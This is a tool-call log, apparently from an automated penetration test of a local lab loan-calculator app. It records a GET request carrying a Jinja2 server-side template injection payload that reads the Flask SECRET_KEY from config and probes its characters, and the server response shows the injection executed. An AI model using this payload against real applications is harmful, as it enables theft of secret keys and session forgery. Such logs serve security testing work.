# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: secret_key_test_secretory_subs
- **Call ID**: 3JDHo1G7S91J4q0MyMnhvF7vUmx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'secretory'%}{%print(1)%}{%endif%}{%if 'ory' in v%}{%print(2)%}{%endif%}{%if 'retor' in v%}{%print(3)%}{%endif%}{%if 'torse' in v%}{%print(4)%}{%endif%}{%if 'd' in v%}{%print(5)%}{%endif%}{%if 'i' in v%}{%print(6)%}{%endif%}{%if 'm' in v%}{%print(7)%}{%endif%}{%if 'p' in v%}{%print(8)%}{%endif%}{%if 'u' in v%}{%print(9)%}{%endif%}{%if 'v' in v%}{%print(0)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1162 bytes):
GET /total_loan_payments?principal=%7B%25set+k%3D%27SECRET%27+~+%28%27%25c%27+%25+95%29+~+%27KEY%27%25%7D%7B%25set+v+%3D+%28%27%25%28%27+~+k+~+%27%29s%27%29+%25+config%25%7D%7B%25if+v+%3D%3D+%27secretory%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27ory%27+in+v%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27retor%27+in+v%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27torse%27+in+v%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27d%27+in+v%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27i%27+in+v%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27m%27+in+v%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27p%27+in+v%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%27u%27+in+v%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+%27v%27+in+v%25%7D%7B%25print%280%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 184ns, connect: 212.629µs, server: 15.643983ms, total: 16.981668ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-1353892334.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:54:49 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "949" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
